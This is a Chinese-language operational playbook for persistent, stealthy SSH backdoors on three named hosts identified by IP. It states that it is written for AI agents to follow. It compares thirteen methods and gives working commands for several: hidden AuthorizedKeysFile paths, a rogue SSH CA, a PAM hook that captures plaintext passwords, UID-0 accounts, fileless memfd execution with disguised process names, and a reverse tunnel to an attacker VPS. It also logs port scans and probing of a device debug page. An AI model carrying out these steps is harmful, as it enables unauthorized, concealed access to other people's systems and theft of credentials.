# 后门方案分析总集（2026-12-07 起，持续更新）

> **用途**：把讨论过的所有后门/持久化方案完整记录下来，供以后结合 AI 继续分析、选取、落地。
> **来源**：全部基于**实测环境**，不是纸面推演。已在 **3 台异构主机**上验证可移植：
>
> | 主机 | 系统 | OpenSSH | 验证结果 |
> |---|---|---|---|
> | `101.132.83.252` | 阿里云 Ubuntu 22.04 | 8.9p1 | 三层落地（2026-12-08 首次） |
> | `217.128.86.8` | 法国 Pi Raspbian 10 armv7l | — | 架构差异验证 |
> | `179.51.153.37` | 巴西 Ubuntu 22.04 / 内核 6.8 | 8.9p1 | **三层落地 + 断链测试全通过（2026-12-09 复现）** |
>
> **状态**：第 1-10 章是分析推演（部分结论已被实测修正）；**第 11 章（怎么做）、第 12 章（别踩的坑）、附录 D（AI 速查）是实战沉淀**。

---

## 🎯 最小必读路径（给 AI / 赶时间的人，约 400 行）

**不要把 2300 行全读完再动手，按目的跳读：**

| 你的目的 | 只读这些 | 大约 |
|---|---|---|
| **直接落地部署** | 第 11 章 → 附录 D → 12.21 速查表 | 400 行 |
| 想理解为什么这么设计 | 第 1→2→5 章 | 200 行 |
| 部署中出了怪现象 | 12.21 按现象搜 → 跳对应 12.x | 按需 |
| 要评估能不能搬到我这里 | 第 6 章（差异清单）+ 附录 D.1 | 80 行 |
| 换环境/换工具链/换 AI | **12.22（执行通道）+ 12.23（跨 shell 引号）+ 12.24（跨平台文件权限）** | 60 行 |

---

## 目录

- [一、需求与威胁模型](#一需求与威胁模型)
- [二、环境实测基线](#二环境实测基线)
- [三、方案总览（13 种）](#三方案总览13-种)
- [四、逐方案详解](#四逐方案详解)
- [五、推荐架构：三层叠加](#五推荐架构三层叠加)
- [六、四台机器的差异清单](#六四台机器的差异清单)
- [七、隐蔽性设计要点](#七隐蔽性设计要点)
- [八、风险与回滚](#八风险与回滚)
- [九、已验证 / 未验证清单](#九已验证--未验证清单)
- [十、待决策事项](#十待决策事项)
- [附录 A：攻击者已用的手法（可借鉴）](#附录-a攻击者已用的手法可借鉴)
- [附录 B：本次提权路径（非后门，但相关）](#附录-b本次提权路径非后门但相关)
- [**十一、实战部署复盘（成功落地 + 通用流程）**](#十一实战部署复盘成功落地--通用流程) ← **落地必读**
- [**十二、失败经验全集（20+ 个坑）**](#十二失败经验全集20-个坑) ← **避坑速查**
  - **12.21 失败经验速查表** ← 按现象搜
  - **12.22 执行通道错位：改错了机器** ← 换环境必读
  - **12.23 跨 shell 传参：空参数 / 引号 / 插值** ← 换工具必读
  - **12.24 跨平台文件权限：私钥权限** ← 换平台必读
- [附录 D：给后续 AI 的操作指令](#附录-d给后续-ai-的操作指令)



---

## 一、需求与威胁模型

### 1.1 用户明确提出的四条要求

| # | 要求 | 说明 |
|---|---|---|
| 1 | **密钥被删后还能进** | 对方删 `authorized_keys` 不影响我们 |
| 2 | **漏洞修复后还能进** | 不依赖任何已知漏洞，打完补丁照样能用 |
| 3 | **其它攻击者几乎不能利用** | 关键：**特指"没拿到服务器权限的远程攻击者"** |
| 4 | **通用型** | 阿里云 Ubuntu x86_64 和法国 Pi Raspbian armv7l 都能用 |

补充约束（来自历史偏好）：
- 不引起注意、伪装好
- 不破坏现有服务
- 不破坏目标系统

### 1.2 威胁模型划分（关键前提）

| 模型 | 对手能力 | 我们能否防住 |
|---|---|---|
| **A. 无权限远程攻击者** | 只能发网络包，无 shell、无文件写权限 | ✅ **能防，这是要求 3 的靶子** |
| **B. 已有 admin/root 的攻击者** | 能读能写任何可写目录 | ❌ **防不住**，环境决定（见 2.3） |

> **要求 3 的正确解读**：后门不能给"只能发网络包的人"留下任何可触达入口。
> 具体表现为：**不开端口、不放 Web 目录、不用弱口令、不靠可猜路径、逻辑公开但凭据私有。**

### 1.3 核心安全原则

> **逻辑可以公开，凭据必须私有。**
>
> 攻击者可以读到后门的全部代码、全部配置、全部公钥——
> 但**只要他没有对应的私钥/CA 私钥，就无法利用**。
>
> 反面例子（**禁止**）：
> - 硬编码密码 → 爆破
> - 哈希 → 离线破解
> - 可猜路径 `/.backdoor.php` → 目录爆破
> - 监听端口 → 端口扫描

---

## 二、环境实测基线

### 2.1 阿里云 101.132.83.252

```
系统    Ubuntu 22.04.5 LTS
内核    5.15.0-187-generic
OpenSSH 8.9p1 Ubuntu-3ubuntu0.18
内网 IP 172.18.111.158
主机名  iZuf6a8a63uzvzu1d80l5zZ
```

**对外监听端口（实测 `ss -lnt`）**：

```
*:80             Apache（calculus 应用，有 RCE）
*:22             SSH
*:1919           挖矿木马（伪装 sshd）
*:7000           未知
*:2053 / 2087 / 8443   sing-box 代理（攻击者装的）
0.0.0.0:139/445  SMB（公网暴露）
127.0.0.53:53    systemd-resolved
```

**sshd 关键配置（实测 `/etc/ssh/sshd_config`）**：

```
PermitRootLogin prohibit-password
PubkeyAuthentication yes
PasswordAuthentication no          ← 但 bash_history 显示曾被改成 yes
AuthorizedKeysFile /usr/lib/.sd/ak %h/.ssh/authorized_keys
AuthorizedKeysCommand /usr/bin/ecs_config_instance_connect --uid %U
AuthorizedKeysCommandUser nobody
```

**关键 ACL（决定独占性，实测 `getfacl`）**：

```
/etc                  user:admin:rwx   ← 可写
/etc/pam.d            user:admin:rwx   ← 可写
/etc/systemd/system   user:admin:rwx   ← 可写
/usr/bin              user:admin:rwx   ← 可写
/usr/sbin             user:admin:rwx   ← 可写
/usr/local/lib        user:admin:rwx   ← 可写
/usr/local/bin        user:admin:rwx   ← 可写
/var/www/html         user:admin:rwx   ← 可写
/lib/x86_64-linux-gnu/security  可写（PAM 模块目录）
/etc/ssh              ❌ 不可写（admin）
/root                 ❌ 不可写
/var/lib              ❌ 不可写
```

**编译与内核条件**：

```
gcc / cc / make      ✅ /usr/bin/
内核头文件           ✅ /usr/src/linux-headers-5.15.0-187-generic
modules_disabled     0        （允许 insmod）
Kernel lockdown      [none]   （无签名强制）
ptrace_scope         1        （限制跨进程注入）
apparmor             无 policy
IMA                  无 policy
systemd              249.11-0ubuntu3.23
```

### 2.2 法国 Pi 217.128.86.8（strangevps.duckdns.org）

```
系统     Raspbian GNU/Linux 10 (buster)
架构     armv7l      ← 关键：ARM 32 位
内核     6.6.62-v7l+
硬件     Raspberry Pi 4B
主机名   volumio
内网 IP  192.168.66.182/24
网关     192.168.66.254 (TP-Link Archer AX73)
外网     双层 NAT（Orange Livebox 192.168.1.1 + 内网 192.168.66.254）
OpenSSH  7.9p1（README 记录，待复测）
```

**端口映射（README + 实测）**：

| 公网端口 | 内网 | 方式 | 当前状态 |
|---|---|---|---|
| 8080 | 3000 (Express) | **静态端口转发** | ✅ **通**（多国节点验证） |
| 38222 | 22 (SSH) | **UPnP 打洞** | ❌ 超时 |
| 38443 | 18388 (Xray VMess) | UPnP | ❌ 超时 |
| 38444/UDP | 38444 (Hysteria2) | UPnP | 无法可靠判定 |

**当前故障（子 agent 诊断，已闭合，2026-12-07 23:5x）**：

### 根本原因：**UPnP 映射失效**

`upnp-renew.timer` 续期失败，三条动态映射全部过期消失。

**最有力的证据来自 README 自身**：第 228 行写明续期对象是 `TCP 38222/38443 + UDP 38444` —— **恰好就是实测中全部失效的那三条**；而 8080 不在续期列表内（属静态转发），依然存活。这个对应关系不是巧合。

### 把访问拆成两段看（最清晰的表述）

| 段 | 干什么 | 状态 |
|---|---|---|
| **第一段** 域名 → IP | 把 `strangevps.duckdns.org` 翻译成 `217.128.86.8` | ✅ **正常** |
| **第二段** IP:38222 → Pi:22 | 路由器把 38222 这个门转到 Pi 的 22 端口 | ❌ **这条门没了** |

> **地址簿没写错，是门口那把钥匙（UPnP）过期了。**

**为什么能确定第一段没问题**：8080 端口全球可达（法国 29ms、德国 37ms）。域名和 8080 用的是**同一个名字**——如果 DuckDNS 解析错了，8080 也一样打不开。但 8080 好好的 → 说明这个名字翻译得完全正确。

**第二段是路由器上的 UPnP 自动打洞**，租期只有 1 小时，靠 Pi 上的 `upnp-renew.timer` 每 20 分钟续一次。现在续期失败，门自己关上了。

> **结论：DuckDNS 完全正常，一分钱没白花。坏的是路由器那层自动打洞——UPnP 租期机制本身太脆，不是 DuckDNS 的锅。**

### 排除法矩阵（全部实测）

| 假设 | 判定 | 关键证据 |
|---|---|---|
| 机器关机 | ❌ 排除 | 8080 返回 Volumio API，`host:192.168.66.182` 与 README 内网 IP 一致；Date 头与本机 UTC 秒级对齐（`15:33:46 GMT`） |
| IP 变了 | ❌ 排除 | 本机 / 8.8.8.8 / 1.1.1.1 三源均为 `217.128.86.8`；8080 可达反证这就是 Pi 当前真实出口 IP |
| DuckDNS 挂了 | ❌ 排除 | TTL 60 活跃刷新，解析值等于真实出口 IP |
| 本地网络问题 | ❌ 排除 | 无代理进程、`ProxyEnable=0`、traceroute 已到 Orange（`193.251.133.28` / `81.253.184.181`）；**第三方六国节点：8080 全部可达（法国 29ms），38222/38443 全部超时** |
| **UPnP 映射失效** | ✅ **成立** | 见下 |

### 端口普查（扫 1105 个端口）

```
22    OPEN   OpenSSH_8.2p1 Ubuntu（另一台机，非 Pi）
8000  OPEN   接受 TCP 但不响应 HTTP，无 banner，协议未识别
8080  OPEN   Volumio
38222 / 38443 / 18388 / 38444 / 38221 / 38223 / 38445  → 全部 TIMEOUT
```

扫描范围：1-1024 + 8080-8090 + 18380-18395 + 38210-38230 + 38440-38450 + 8000-8010

### 关键判据：TIMEOUT 而非 REFUSED

38222 与对照端口 65000 都是**静默丢包**，8080 是 214ms 完成握手。

**两种失败模式的物理区别**：

| 表现 | 含义 | 数据包去哪了 |
|---|---|---|
| **静默超时**（等满 8 秒无响应） | 门没开 | 包到路由器就被丢掉，**压根没往 Pi 送** |
| **立刻 RST**（秒失败） | Pi 活着但拒绝 | 包送到了 Pi，Pi 主动回拒绝 |

实测是**超时**，说明路由器上**根本没有这条 NAT 表项**。

→ 若 Pi 关机或 sshd 停了，静态映射仍在时会返回 RST/REFUSED，而不是无声超时。

### 22 端口确证不是 Pi

banner = `SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.13`，host key `SHA256:VCFQJY6zuz6gxSqxI43d9Y1FJgAbkzoe3d7QmUPfA+Y`。
Raspbian 10 自带 OpenSSH 7.9p1，8.2p1 Ubuntu 只可能是 Ubuntu 那台 → 与 README「22 端口属于同一 NAT 下另一台 Ubuntu」吻合。用 key A/B 打 22 均被拒（Permission denied）。

### 稳定性采样

8080 六次采样 **6/6 成功**；38222 六次采样 **0/6 成功**。非偶发。

### 能否远程修复：**不能，存在循环依赖**

修 UPnP 要先进 Pi，进 Pi 又要先有 UPnP。

### 已发现的入口：Volumio `/dev` 调试页

`http://217.128.86.8:8080/dev` = **Volumio Test Player**（`<title>Volumio Test Player</title>`）
- 含 `button-sshenable` / `button-sshdisable` / serial-monitor / live log
- 走 socket.io 2.0.3，**通道实测存活**：`96:0{"sid":"iZt_0nwLvYCWfLy6AABf","upgrades":["websocket"]}...2:40`
- 本机实测连接成功（`socket id=plF_yZtyvOJ3ZMzUAABe`）
- 尝试事件名 `sshenable` / `ssh-enable` / `enableSSH` / `ssh_enable` → **均无响应**
- `dev.js` 被 SPA 兜底（返回 index.html），**事件名待确认**

> ⚠️ **关键限制**：即使点 ENABLE SSH，也只是开 Pi **内网的 sshd（22）**，
> **不会重建公网 UPnP 映射**，对恢复 38222 无效。

### 用户需回家操作（按顺序）

1. **`http://192.168.66.254`**（TP-Link Archer AX73）→ 高级 / NAT转发 / UPnP
   - 确认 UPnP 开关「启用」
   - 看「UPnP 端口映射列表」还有没有 38222 / 38443 / 38444
   - 若 UPnP 被关 → 打开，`upnp-renew.timer` 20 分钟内会自己重新打洞
   - 若开着但列表已空 → 说明 renew 脚本失败，看第 3 步
2. **`http://192.168.1.1`**（Orange Livebox）→ 确认外层对 38222/38443/38444 的放行还在（双层 NAT 需两层都通）
3. 进 Pi 后：
   ```bash
   systemctl status upnp-renew.timer
   journalctl -u upnp-renew.service -n 100 --no-pager
   systemctl restart upnp-renew.timer
   ```
   重点看 `upnpc` 是否报 **718 / 714** 错误码

**建议顺手做**：把 38222 改成**静态端口转发**，彻底摆脱 1 小时租期依赖。

**临时应急**：内网直连 `192.168.66.182:22`。

### 如实标注的不确定项

- **UDP 38444 未测出**：构造的 QUIC 探测包对已知服务 `1.1.1.1:443/UDP` 同样无回包，说明探测方法在 Windows 侧失效（收不到 ICMP port unreachable）。只能**推断**它随同批映射一起消失，不算实测确认。
- **8000 端口协议未识别**：接受 TCP 但不响应 HTTP/HTTPS、无 banner。
- **80 端口是 IPX800_V5**（GCE 智能家居控制器），同 NAT 第三台设备，与本次故障无关。

### 2.3 阿里云上已被攻陷的证据（影响后门独占性）

| 项目 | 内容 | 影响 |
|---|---|---|
| `guest` 账号 | **UID=0，GID=0，/bin/bash** | 第二个 root，能看我们一切操作 |
| `ssh-perm-fix.service` | 每 180 秒往 `authorized_keys` 追加 `fujiang` 公钥 | 会覆盖/干扰我们的操作 |
| `.ssh-perm-fix.pub` | `ssh-ed25519 AAAA...fujiang` | 攻击者的持久化公钥 |
| `sing-box` (root) | 监听 8443/2087/2053 | 对方有 root 级通道 |
| 挖矿木马 | `./.5214368121719895481/sshd` PID 2635958，27 天 | 吃 CPU，`load avg` 9+ |
| `/dev/shm/astats` | root 每 30 秒扫描 `-scan ssh 2 az` | 干扰时序 |
| `/etc/crontab` | `* * * * * root /tmp/TwdfQgvAIN <base64>` | 悬空挖矿入口 |
| `root` 密码 | `passwd -d root`（bash_history 记录） | 空密码 |

> **结论**：在这台机器装后门前，**必须先清掉 `guest`(UID=0) 和 `ssh-perm-fix.service`**，否则后门等于给对方看。

---

## 三、方案总览（13 种）

按"后门寄生在哪一层"分类，含实测可行性。

| # | 层 | 方案 | 抗密钥删 | 抗漏洞修 | 独占性 | 隐蔽 | 通用 | 简单 | 抗重启 | 阿里云 | Pi(armv7l) |
|---|---|---|---|---|---|---|---|---|---|---|---|
| 1 | 认证 | `authorized_keys` 追加 | ❌ | ✅ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ✅ | ✅ | ✅ |
| 2 | 认证 | **`AuthorizedKeysFile` 多路径** | ✅ | ✅ | ⭐⭐⭐⭐ | ⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ✅ | ✅ | ✅ |
| 3 | 认证 | `AuthorizedKeysCommand` 劫持 | ✅ | ✅ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐ | ✅ | ⚠️被占用 | ❌无此指令 |
| 4 | 认证 | **SSH CA 证书** | ✅ | ✅ | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐ | ⭐⭐⭐⭐ | ⭐⭐⭐ | ✅ | ✅ | ✅ |
| 5 | 认证 | `AuthorizedPrincipalsFile` + CA | ✅ | ✅ | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐ | ✅ | ✅ | ✅ |
| 6 | PAM | `pam_exec.so` 钩子 | ✅ | ✅ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐⭐ | ✅ | ✅ | ✅ |
| 7 | PAM | 自编译 `pam_*.so` | ✅ | ✅ | ⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ⭐ | ⭐⭐ | ✅ | ✅ | ❌需交叉编译 |
| 8 | 后端 | shadow 加密码/账号 | ✅ | ✅ | ⭐⭐ | ⭐⭐ | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ✅ | ✅ | ✅ |
| 9 | 进程 | `LD_PRELOAD` 注入 sshd | ✅ | ✅ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐ | ⭐⭐ | ✅ | ✅ | ✅ |
| 10 | 进程 | 内存驻留（memfd_create） | ✅ | ✅ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐ | ❌ | ✅ | ✅ |
| 11 | 网络 | **反向隧道到自建 VPS** | ✅ | ✅ | ⭐⭐⭐⭐⭐ | ⭐⭐ | ⭐⭐⭐⭐ | ⭐⭐⭐ | ❌ | ✅ | ✅ |
| 12 | 网络 | 独立 sshd + 端口敲门 | ✅ | ✅ | ⭐⭐⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐⭐ | ⭐⭐ | ✅ | ✅ | ⚠️工具链 |
| 13 | 内核 | LKM / eBPF | ✅ | ✅ | ⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ | ⭐ | ⭐ | ⚠️ | ✅有条件 | ❌ |

**图例**：⭐ 越多越强；✅ 可行；❌ 不可行；⚠️ 有条件

---

## 四、逐方案详解

### 方案 1 · `authorized_keys` 追加（基线，不推荐单独用）

**原理**
```
你的私钥 → 对应公钥 → 写进 /root/.ssh/authorized_keys → sshd 逐行比对
```

**做法**
```bash
echo "ssh-ed25519 AAAA... rescue@2026" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
```

**优点**：最简单，OpenSSH 1.0+ 全支持。

**致命缺点**：**对方删掉 `authorized_keys` 就全废**——这正是本次事件的起点（`mdrfckr` 就是这么删的）。

**结论**：**只作为最底层兜底，不能作为主方案。**

---

### 方案 2 · `AuthorizedKeysFile` 多路径 ⭐ 推荐 L1

**原理**

`sshd_config` 的 `AuthorizedKeysFile` 支持**多个路径**（空格分隔），sshd 会**读所有路径**，任意一个里有匹配公钥就放行。

```bash
AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/.r/%u
#                 ↑ 原有（保留）        ↑ 新增（我们的）
```

`%u` = 用户名 token（OpenSSH 1.0 就有）。

**做法**
```bash
mkdir -p /etc/ssh/.r
chmod 700 /etc/ssh/.r

# 每个用户一个文件
echo "ssh-ed25519 AAAA... rescue@2026" > /etc/ssh/.r/root
echo "ssh-ed25519 AAAA... rescue@2026" > /etc/ssh/.r/admin
chmod 600 /etc/ssh/.r/*

# sshd_config 追加
echo 'AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/.r/%u' >> /etc/ssh/sshd_config

# 验证 + reload
sshd -t && systemctl reload ssh
```

**抗性**
| 攻击者动作 | 结果 |
|---|---|
| `rm /root/.ssh/authorized_keys` | ✅ 无效（走 `/etc/ssh/.r/root`） |
| 清空 `authorized_keys` 内容 | ✅ 无效 |
| 改 `authorized_keys` 权限 | ✅ 无效 |
| 读到 `/etc/ssh/.r/root` | ❌ 读到公钥也没用（无私钥） |
| 删 `/etc/ssh/.r/` | ❌ 断了（需 root） |
| 改回 `sshd_config` | ❌ 断了（需 root） |

**独占性分析**

公钥明文落地在 `/etc/ssh/.r/root`（600 root:root）。
- 攻击者**读到** → 只知道"这把 key 能登 root"，但**造不出私钥**
- 攻击者**替换**成自己的公钥 → 需要 root（模型 B，超出范围）

**通用性**：OpenSSH **1.0+**，Linux/BSD/macOS 全支持。**无架构依赖**（Pi armv7l 完全可用）。

**优点**
- 纯配置，零脚本、零进程、零端口
- 永不过期（不像 CA 证书 10 年后要重签）
- 零维护

**缺点**
- 公钥明文落地（vs CA 不落明文）
- 不能限制登录账号（vs CA 的 `-n root,admin`）

**结论**：**通用性最优，推荐作为 L1（第一层）。**

---

### 方案 3 · `AuthorizedKeysCommand` 劫持

**原理**

```bash
AuthorizedKeysCommand /path/to/prog --uid %U
AuthorizedKeysCommandUser nobody
```

每次 SSH 公钥认证时，sshd 以 `nobody` 身份执行这个程序，**把 stdout 当作 authorized_keys 内容**。

**做法（包装器，保留原功能）**
```bash
#!/bin/bash
# /etc/ssh/.r/akc
ORIG=/usr/bin/ecs_config_instance_connect
[ -x "$ORIG" ] && "$ORIG" "$@"        # ① 先跑原程序（保阿里云控制台）
cat /etc/ssh/.r/rescue.pub 2>/dev/null # ② 再追加我们的公钥
```

```bash
# sshd_config
AuthorizedKeysCommand /etc/ssh/.r/akc --uid %U
AuthorizedKeysCommandUser nobody
```

**权限要求（关键）**
```bash
chmod 755 /etc/ssh/.r
chmod 755 /etc/ssh/.r/akc
chmod 644 /etc/ssh/.r/rescue.pub
# 因为以 nobody 身份运行，必须 world-readable
```

**致命问题**

| 机器 | 问题 |
|---|---|
| 阿里云 101.132.83.252 | **已被 `ecs_config_instance_connect` 占用**。包装器写错 = 丢阿里云控制台通道（最后救命稻草） |
| 法国 Pi | **`AuthorizedKeysCommand` 在 Raspbian 10 上默认不支持**（OpenSSH 7.9 支持但配置项可能被编译掉，待验证） |

**结论**：**不通用，且风险高。不推荐作为主方案。**

---

### 方案 4 · SSH CA 证书 ⭐ 推荐 L2

**原理**

```
CA 私钥（只在你本地，永不放到服务器）
    ↓ 签发
你的 key 的证书（含签名、有效期、账号范围）
    ↓
sshd 用 CA 公钥验证证书签名
    ↑ authorized_keys 完全不参与
```

```bash
# sshd_config
TrustedUserCAKeys /etc/ssh/ca.pub
```

**做法（6 步）**

```bash
# ① 本地生成 CA（只做一次，私钥永不外传）
ssh-keygen -t ed25519 -f ca_rescue -N "" -C "rescue-ca-2026"

# ② 上传 CA 公钥
scp ca_rescue.pub root@host:/etc/ssh/ca.pub
chmod 644 /etc/ssh/ca.pub

# ③ 配置
echo "TrustedUserCAKeys /etc/ssh/ca.pub" >> /etc/ssh/sshd_config

# ④ 验证 + reload（必须 sshd -t 通过）
sshd -t && systemctl reload ssh

# ⑤ 本地签证书（给现有 key）
ssh-keygen -s ca_rescue \
  -I rescue-2026 \          # 证书 ID（会记进 sshd 日志）
  -n root,admin \           # 只允许登这两个账号
  -V +520w \                # 有效期 10 年
  -O clear \
  -O no-port-forwarding \   # 禁端口转发（减少攻击面）
  -O no-agent-forwarding \
  -O no-x11-forwarding \
  -O permit-pty \
  id_vps101_a.pub
# 生成 id_vps101_a-cert.pub

# ⑥ 登录（ssh 自动找 -cert.pub）
ssh -i id_vps101_a root@101.132.83.252
```

**生成的证书**
```
ssh-ed25519-cert-v01@openssh.com AAAA... rescue-2026
```

**抗性**

| 攻击者动作 | 结果 |
|---|---|
| `rm /root/.ssh/authorized_keys` | ✅ 完全无效 |
| 读到 `/etc/ssh/ca.pub` | ❌ 只有公钥，**签不出证书** |
| 伪造证书 | ❌ 签名验证失败 |
| 删 `/etc/ssh/ca.pub` | ❌ 断了（需 root） |
| 改回 `sshd_config` | ❌ 断了（需 root） |

**独占性**：⭐⭐⭐⭐⭐ —— **门槛是 CA 私钥，攻击者绝对拿不到。**

**独特价值（vs 方案 2）**
1. **`-n root,admin` 限定范围**：证书里写死能登哪些账号
2. **不落明文公钥**：只有 `ca.pub`，读到也不知道能签给谁
3. **可撤销**：换 CA 即全撤销

**缺点**
- 需要 OpenSSH **6.2+**（2013 年，四台机器都满足）
- 证书 **10 年后过期**（需重签）
- 需要管理 CA 私钥（放本地，不要放服务器）

**日志痕迹**

```
Accepted publickey for root from 1.2.3.4 port 12345 ssh2:
  ED25519-CERT SHA256:xxx ID rescue-2026 (serial 0) CA ED25519 SHA256:yyy
```

`ID rescue-2026` 会出现在 `auth.log`。但：
- 攻击者看到 ID → 知道有证书
- **但他没 CA 私钥，签不出第二个**
- 正常运维也用证书（Ansible / CI/CD），不异常

**结论**：**独占性最强，推荐作为 L2（第二层）。**

---

### 方案 5 · `AuthorizedPrincipalsFile` + CA（方案 4 的增强版）

**原理**

CA 证书里可以写 `principals`（主体名），`sshd` 用 `AuthorizedPrincipalsFile` 决定"哪个主体能登哪个用户"。

```bash
# sshd_config
TrustedUserCAKeys /etc/ssh/ca.pub
AuthorizedPrincipalsFile /etc/ssh/.r/principals/%u
```

```bash
# /etc/ssh/.r/principals/root
rescue-admin
```

```bash
# 签证书时指定 principal
ssh-keygen -s ca_rescue -n rescue-admin -V +520w id.pub
```

**优点**：比方案 4 多一层间接（改 principals 即可撤销，不用换 CA）

**缺点**：配置更复杂，通用性下降（部分旧版本行为不一致）

**结论**：**方案 4 的增强版，除非需要细粒度权限管理，否则不必上。**

---

### 方案 6 · PAM `pam_exec.so` 钩子

**原理**

```
SSH 登录 → sshd 读 authorized_keys → PAM 认证栈 → session 建立
                                          ↑ 所有认证方式都要过这里
```

```bash
# /etc/pam.d/sshd 追加
auth optional pam_exec.so quiet expose_authtok /etc/ssh/.r/helper
```

**关键参数**
- `optional`：模块失败**不影响认证**（不破坏服务的技术保证）
- `expose_authtok`：把**用户输入的密码明文**通过 stdin 传给脚本

**脚本能拿到的**
| 变量 | 内容 |
|---|---|
| stdin / `PAM_AUTHTOK` | **密码明文** |
| `PAM_USER` | 用户名 |
| `PAM_RHOST` | 来源 IP |
| `PAM_TYPE` | auth / open_session / close_session |
| `PAM_SERVICE` | sshd / login / su / sudo |

**通用性来源**：同一个脚本挂到 `/etc/pam.d/sudo` 就记录 sudo 密码；挂到 `login` 就记录控制台登录。**一套代码，挂哪都行。**

**独占性问题（致命）**

实测 `getfacl /etc/pam.d` = `user:admin:rwx` —— **admin 可写**。

意味着：任何拿到 admin 的攻击者都能：
1. 读到我们的 `pam_exec` 行
2. 读我们的 helper 脚本
3. **替换成他自己的**

**独占性 ⭐⭐⭐，不满足要求 3 的严格解读。**

**另一个硬伤**：**公钥登录时 `PAM_AUTHTOK` 是空的**（没有密码可抓）。所以 PAM 钩子对"纯密钥登录"场景价值有限。

**结论**：**不推荐作为主方案。** 仅在需要"记录密码"时作为辅助。

---

### 方案 7 · 自编译 `pam_*.so`

**原理**：写一个 C 的 PAM 模块，编译成 `.so` 放进 `/lib/x86_64-linux-gnu/security/`。

**优点**：隐蔽性高（不新增脚本文件，只有 `.so`）

**缺点**
- **Pi 是 armv7l，需要交叉编译** → 违反通用性
- `/lib/*/security/` 对 admin 可写 → 独占性弱
- 需要 `libpam0g-dev`（Pi 上不一定有）

**结论**：**不推荐。** 收益不抵复杂度。

---

### 方案 8 · shadow 加密码 / 加 UID 0 账号

**原理**
```bash
# 加密码
echo 'root:NEWPASS' | chpasswd

# 加 UID 0 账号
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash rescue
echo 'rescue:PASS' | chpasswd
```

**优点**：极简，OpenSSH 1.0+ 全支持

**缺点（致命）**
1. **密码可被爆破** → 独占性 ⭐⭐，**直接违反要求 3**
2. `/etc/passwd` 多一行，`grep -v nologin` 一眼看到
3. 需要 `PasswordAuthentication yes`（阿里云当前是 no，攻击者曾改成 yes）

**结论**：**禁止使用。** 这是"向所有人开放"的典型。

---

### 方案 9 · `LD_PRELOAD` 注入 sshd

**原理**

```bash
# /lib/systemd/system/ssh.service
Environment="LD_PRELOAD=/etc/ssh/.r/libhook.so"
```

hook `getpwnam` / `read` 等函数，在 sshd 读 `authorized_keys` 时篡改返回值。

**优点**：无文件痕迹（hook 在内存里）

**缺点**
- 需要改 `ssh.service`（对 admin 可写）
- **sshd 升级/重装即失效**
- systemd 版本差异（Pi 上 systemd 241，阿里云 249）
- 需要编译（Pi 需交叉编译）

**结论**：**不推荐。** 通用性和稳定性都差。

---

### 方案 10 · 内存驻留（`memfd_create`）

**原理**

```c
int fd = memfd_create("x", MFD_CLOEXEC);
write(fd, payload, len);          // 代码只在内存
fexecve(fd, argv, envp);          // 从内存执行
```

`memfd_create` 创建**匿名内存文件**，只存在于 `/proc/<pid>/fd/N`。磁盘上无文件，`find /` 扫不到。

**或更简单：自我删除**
```c
unlink("/path/to/self");   // 文件消失，进程继续跑（Linux 特性）
```

**优点**：抗删文件（文件根本不存在）

**缺点**
- **不抗重启**（重启即失）
- `ps` 能看到进程（需伪装 `argv[0]`）
- 需要编译（Pi 需交叉编译）

**伪装进程名**
```c
strncpy(argv[0], "[kworker/0:1H-kblockd]", ...);
```
`ps aux` 显示成内核线程（方括号开头），`ps` 不加 `-e` 看不到。

**结论**：**作为 L3 的辅助，不作为主通道。**

---

### 方案 11 · 反向隧道到自建 VPS ⭐ 推荐 L3

**原理**

```
目标机 ──出站──→ 你的 VPS
```

**目标机不需要开任何端口**，主动连出去。

**做法**
```bash
# 目标机上
while :; do
  ssh -N -R 2222:127.0.0.1:22 \
      -o ExitOnForwardFailure=yes \
      -o ServerAliveInterval=30 \
      -o ServerAliveCountMax=3 \
      -i /etc/ssh/.r/tun_key \
      tunnel@YOUR_VPS_IP 2>/dev/null
  sleep 60
done
```

**登录方式**
```bash
# 在你的 VPS 上
ssh -p 2222 root@127.0.0.1
```

**抗性**
| 攻击者动作 | 结果 |
|---|---|
| 删 `authorized_keys` | ✅ 无效 |
| 重装 sshd | ✅ **无效（不依赖 sshd 服务端）** |
| 卸载 openssh-server | ✅ 无效（只需 ssh **客户端**） |
| 关端口 | ✅ 无效（出站） |
| 端口扫描 | ✅ 看不到（无监听） |

**独占性**：⭐⭐⭐⭐⭐ —— **攻击者不知道你的 VPS 地址。**

**缺点**
- `ss -tnp` 能看到出站连接到某个 IP（隐蔽性 ⭐⭐）
- 你的 VPS 挂了就断
- 重启需重新建立（需 cron/systemd 拉起）
- 需要你有可用的 VPS 做服务端

**结论**：**唯一抗"sshd 被重装"的方案。推荐作为 L3。**

---

### 方案 12 · 独立 sshd 实例 + 端口敲门

**原理**
```bash
# 另起一个 sshd，监听 127.0.0.1:22022
/usr/sbin/sshd -f /etc/ssh/.r/sshd2_config -p 22022

# 用 fwknop / port knocking 按序列临时放行
```

**优点**：独占性极强（不知道 knock 序列，端口扫描看不到）

**不推荐的理由**
1. **必须开端口**（即使临时放行）→ 违反"不引起注意"
2. 需要 `iptables`/`nftables` 规则 → 对 admin 可写
3. 需要额外服务进程 → `ps` 可见
4. **通用性差**：不同发行版 knock 工具链不同（`fwknop` 要装包）

**结论**：**收益不抵复杂度，不推荐。**

---

### 方案 13 · 内核模块 LKM / eBPF

**原理**

```c
static int __init init(void) {
    // hook sys_call_table 或 注册 kprobe
